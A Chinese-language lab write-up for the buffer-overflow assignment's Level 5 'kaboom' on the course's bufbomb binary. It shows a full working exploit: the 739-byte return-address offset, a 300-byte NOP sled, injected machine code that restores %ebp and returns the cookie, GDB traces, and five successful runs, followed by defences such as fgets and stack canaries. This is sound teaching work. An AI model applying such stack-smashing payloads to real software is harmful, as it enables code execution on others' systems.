# kaboom（扩展）：一次成功能说明每次都可靠吗？

[实验五](../实验五.pdf)的扩展题 kaboom 对应[缓冲区溢出攻击实验说明](../materials/题目_缓冲区溢出攻击.pdf)的 Level 5。它要求“Nitro”模式下在**同一个进程**里连续满足五次：`getbufn` 返回 cookie 到 `testn`，并保留 `testn` 的栈状态。每次调用的缓冲区地址都不同，所以一个固定栈地址不能直接适用于五轮。下面的地址、寄存器和输出来自 2026-12-26 的 SSH 复核，userid 为仓库默认的 `20241003223`，cookie 为 `0x6a64d17e`。命令都在 `labs/lab05` 目录运行。

## 1. 先造出五份输入，量 `getbufn` 的返回地址偏移

先生成一份原始字节，再把它连在一起：

```sh
cd labs/lab05
make -B build/t06-kaboom.hex
materials/hex2raw < build/t06-kaboom.hex > /tmp/lab05-kaboom.raw
for i in 1 2 3 4 5; do cat /tmp/lab05-kaboom.raw; done > /tmp/lab05-kaboom5.raw
```

`getbufn` 取输入的位置是：

```sh
objdump -M att --no-show-raw-insn --disassemble=getbufn materials/bufbomb
```

```asm
08049c5a <getbufn>:
 8049c5a: push   %ebp
 8049c5b: mov    %esp,%ebp
 8049c5d: sub    $0x2e8,%esp
 ...
 8049c66: lea    -0x2df(%ebp),%eax
 8049c6c: push   %eax
 8049c6d: call   8049709 <Gets>
 ...
 8049c7a: leave
 8049c7b: ret
```

缓冲区从 `$ebp-0x2df` 开始。保存的 `%ebp` 在 `$ebp`，返回地址在 `$ebp+4`，所以从缓冲区开头到返回地址的偏移是 `0x2df + 4 = 0x2e3 = 739` 字节。这与普通 `getbuf` 的 107 字节不同，缓冲区更大，也为一条长 NOP 滑道留出了空间。

## 2. 看 `make_payload.py` 怎样安排 300 个 NOP 和公共入口

打开 [make_payload.py](make_payload.py) 的末尾，它先放 300 个 `0x90`，再接十几字节的机器码：

```text
8d 6c 24 28           lea 0x28(%esp),%ebp
b8 7e d1 64 6a        mov $0x6a64d17e,%eax
68 fe 95 04 08        push $0x080495fe
c3                    ret
```

然后填到偏移 735（`0x2df`），写四个零作为旧的 `%ebp` 占位，再在偏移 739–742 写 `0x55683140`（`NITRO_TARGET`）。有效输入是 743 字节，`hex2raw` 再加一个换行，文件为 744 字节。

为什么不是写某个固定的缓冲区地址？因为五轮缓冲区不在同一个位置。`0x55683140` 是条公共入口，它到各轮缓冲区的距离只要都小于 300，`ret` 就会先走一段 NOP，再到 `缓冲区起点 + 300` 的机器码。

## 3. 在 GDB 里读五次缓冲区地址：0x55683140 都落在滑道内吗

在 `getbufn` 的 `Gets` 返回处设断点，每轮打印 `$ebp-0x2df`：

```gdb
set pagination off
break *0x8049c72
commands
silent
printf "buf=%p\n", $ebp-0x2df
continue
end
run -n -u 20241003223 < /tmp/lab05-kaboom5.raw
```

```text
buf=0x556830d1
buf=0x55683071
buf=0x55683101
buf=0x556830f1
buf=0x556830c1
```

把这些起点与 `0x55683140` 相减：

| 缓冲区起点 | 差值 | 是否落在 300 字节 NOP 内 |
|---:|---:|---|
| `0x556830d1` | `0x6f` = 111 | 是 |
| `0x55683071` | `0xcf` = 207 | 是 |
| `0x55683101` | `0x3f` = 63 | 是 |
| `0x556830f1` | `0x4f` = 79 | 是 |
| `0x556830c1` | `0x7f` = 127 | 是 |

差值最小 63、最大 207，都不超过 300，所以五次都从 `0x55683140` 开始执行 NOP，再走到各自的 `缓冲区起点 + 300`。这就是只写一个固定返回地址还能覆盖五轮的条件。地址每次运行会变，但 739 字节的帧内偏移不变。

## 4. 到了机器码以后，`testn` 的 `%ebp` 从哪里恢复

`getbufn` 的 `leave` 会把偏移 735 的四个零弹进 `%ebp`，于是进入机器码时 `%ebp = 0`。但 `leave` 后的 `%esp` 等于 `getbufn` 原 `$ebp+8`，而调用者 `testn` 的 `%ebp` 是 `getbufn` 的 `$ebp+0x30`；所以执行 `lea 0x28(%esp),%ebp` 就把它算回来。

例如第一轮的 GDB 记录中 `getbufn` 的 `$ebp = 0x556833b0`，调用者 `testn` 的 `$ebp = 0x556833e0`，二者相差 `0x30`；当时的 `%esp` 为 `0x556833b8`，加 `0x28` 得到 `0x556833e0`。接着 `mov $0x6a64d17e,%eax` 设置返回值，`push $0x080495fe` 压入 `testn` 中 `call getbufn` 的下一条指令地址，`ret` 回到那里。

在 `0x80495fe`，`testn` 执行 `mov %eax,-0xc(%ebp)`，然后再次调用 `uniqueval()`、比较 `val == cookie`，最后打印成功消息并调用 `validate(5)`。如果只把 `%eax` 设成 cookie 而没有恢复 `%ebp`，这条 `mov` 就会写向无效地址，这一轮不能算成功。

## 5. 在同一进程里跑五次，数清楚成功消息

```sh
./materials/bufbomb -n -u 20241003223 < /tmp/lab05-kaboom5.raw
echo "exit=$?"
```

```text
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:KABOOM!: getbufn returned 0x6a64d17e
Keep going
Type string:KABOOM!: getbufn returned 0x6a64d17e
Keep going
Type string:KABOOM!: getbufn returned 0x6a64d17e
Keep going
Type string:KABOOM!: getbufn returned 0x6a64d17e
Keep going
Type string:KABOOM!: getbufn returned 0x6a64d17e
VALID
NICE JOB!
exit=0
```

这份输出有五行 `KABOOM!`、四行 `Keep going`，最后一次后才出现 `VALID` 和 `NICE JOB!`。五行 `KABOOM!` 才说明五轮都执行到了 `testn` 的成功分支；只看到一个 `VALID` 或只看退出码，不能证明前四轮成功。

## 6. 为什么 `VALID` 只在第五次出现

看 `validate(5)` 对每个关卡计数的处理。`0x804d134` 处是一个按关卡索引的计数器；传入的 `5` 选到它的一项，然后减一：

```asm
 8049e0d: mov    0x8(%ebp),%eax
 8049e10: mov    0x804d134(,%eax,4),%eax
 8049e17: lea    -0x1(%eax),%edx
 8049e1a: mov    0x8(%ebp),%eax
 8049e1d: mov    %edx,0x804d134(,%eax,4)
 8049e24: mov    0x8(%ebp),%eax
 8049e27: mov    0x804d134(,%eax,4),%eax
 8049e2e: test   %eax,%eax
 8049e30: jle    8049e47
 8049e35: push   $0x804b4f2
 8049e3a: call   puts@plt
```

`0x804b4f2` 是 `"Keep going"`，`0x804b4fd` 是 `"VALID"`。每成功一次，对应计数减一；减完仍大于零就打印 `Keep going`，到零才进入打印 `VALID` 的分支。这个计数存在进程的全局内存中，所以五轮要放在同一个 `bufbomb -n` 进程里才会从同一个值一直减下去；如果每轮重新启动进程，计数又从初始值开始。

## 7. 一次成功为什么不足以说明可靠？

GDB 记录的五轮缓冲区起点从 `0x55683071` 到 `0x55683101` 变化，每次调用都被加上不同的 16 字节对齐栈偏移。只写死某一轮的缓冲区地址，下一次就可能落空；这里靠的是同一个入口在五条 NOP 滑道里的覆盖，以及 `%ebp` 的重算。

要防这类攻击，根因仍是 `Gets` 的长度无上限：换成 `fgets` 并检查长度，五轮都不会有覆盖；栈金丝雀会在返回 `getbufn` 前发现保存的返回地址被改；关闭 `mmap` 区的 `PROT_EXEC` 能拦住滑道上的机器码；把五轮的栈地址和操作都如实记录，才不会被一次通过或最终退出码误导。只随机一次、或者只测一轮，同样不能说明每一轮可靠。

[源码](make_payload.py) · [配套说明](../details/t06-kaboom.md) · [上题](../t05-boom/README.md) · [实验目录](../README.md)
